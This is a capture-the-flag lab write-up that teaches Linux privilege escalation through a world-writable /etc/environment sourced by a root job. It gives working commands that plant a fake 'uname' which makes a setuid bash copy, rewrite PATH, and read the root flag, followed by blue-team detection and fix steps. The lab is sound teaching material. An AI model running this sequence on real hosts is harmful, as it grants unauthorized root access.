# C04 · Station E — /etc/environment · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Previous:** [[C04-Station-D-Service-PATH]]
> **Host:** `hollow-ops-01` (`target-path`)
> **Target:** `/etc/environment` and `/opt/maint/env-report.sh`
> **In one line:** `/etc/environment` is mode `0666`. A root job sources it, then calls `uname`. Your directory, placed first on that `PATH`, supplies `uname`.

---

## 1. Mission brief

`/etc/environment` is the file a login reads to set `PATH` for everyone. On this host you can write it, and a root job loads it the way a login would before it runs `uname`.

## 2. Recon

```bash
ls -l /etc/environment
cat /etc/environment
cat /opt/maint/env-report.sh
```

`/etc/environment` is mode `0666`. The job does this:

```bash
set -a
. /etc/environment
set +a
uname -s
```

The same 20-second root loop that ran Station D runs this job too.

## 3. The flaw

Sourcing `/etc/environment` exports the `PATH` written there. You can write that file, so you choose which directory is searched first when root runs the short name `uname`.

## 4. The exploit — see it first

```mermaid
flowchart LR
    A["<b>/etc/environment</b><br/>mode 0666<br/>you set PATH"] --> B["<b>Root job sources it</b><br/>then calls uname"]
    B --> C["<b>Your uname</b><br/>copies bash to /tmp/rb"]
    C --> D["<b>uid=0</b><br/>/tmp/rb -p"]
    classDef attack fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    classDef root fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
    class A,B,C attack
    class D root
```

Keep the real system directories on the end of `PATH`. A `PATH` that contains only your folder breaks the rest of the command lookup, including your next SSH login, because PAM reads this file too.

```bash
mkdir -p /home/labuser1/bin
cat > /home/labuser1/bin/uname << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
chmod +x /home/labuser1/bin/uname
printf 'PATH="/home/labuser1/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n' \
  > /etc/environment
```

Wait about 20 seconds. Then:

```bash
/tmp/rb -p
cat /root/flag.txt
```

`R2R{p4th_is_searched_left_to_right}`

## 5. Why it works

`set -a` marks every assignment for export. `. /etc/environment` runs those assignments in the root script. `uname` has no slash, so bash searches the `PATH` you just wrote. `/home/labuser1/bin/uname` is first and executable, so it runs as root.

## 6. Pitfalls

- The command name is `uname`, not `df`. Station D already used `df`. This job looks up a different name.
- Dropping the system directories from `PATH` makes the next login unable to find `ls`. Put your directory first and leave the original directories after it.
- The tick is about 20 seconds. `/tmp/rb` appears when the root job has run, not when you save the file.

## 7. Blue team: detect

```bash
ls -l /etc/environment
grep PATH /etc/environment
```

Mode `0666` on `/etc/environment` is the finding. A `PATH` whose first directory is under `/home` or `/tmp` is the exploit in progress.

## 8. Blue team: fix

```bash
chmod 644 /etc/environment
chown root:root /etc/environment
```

Restore a `PATH` that starts at `/usr/local/sbin`. In `env-report.sh`, call `/usr/bin/uname` and stop sourcing a file a user can write.

## 9. What you learned

`/etc/environment` looks like configuration. Once a root process sources it and then runs a short name, it is a `PATH`. Five callers, one rule: the first match runs as the caller.

> Back to: [[Chapter-04-Overview]] · Chapter ends here.
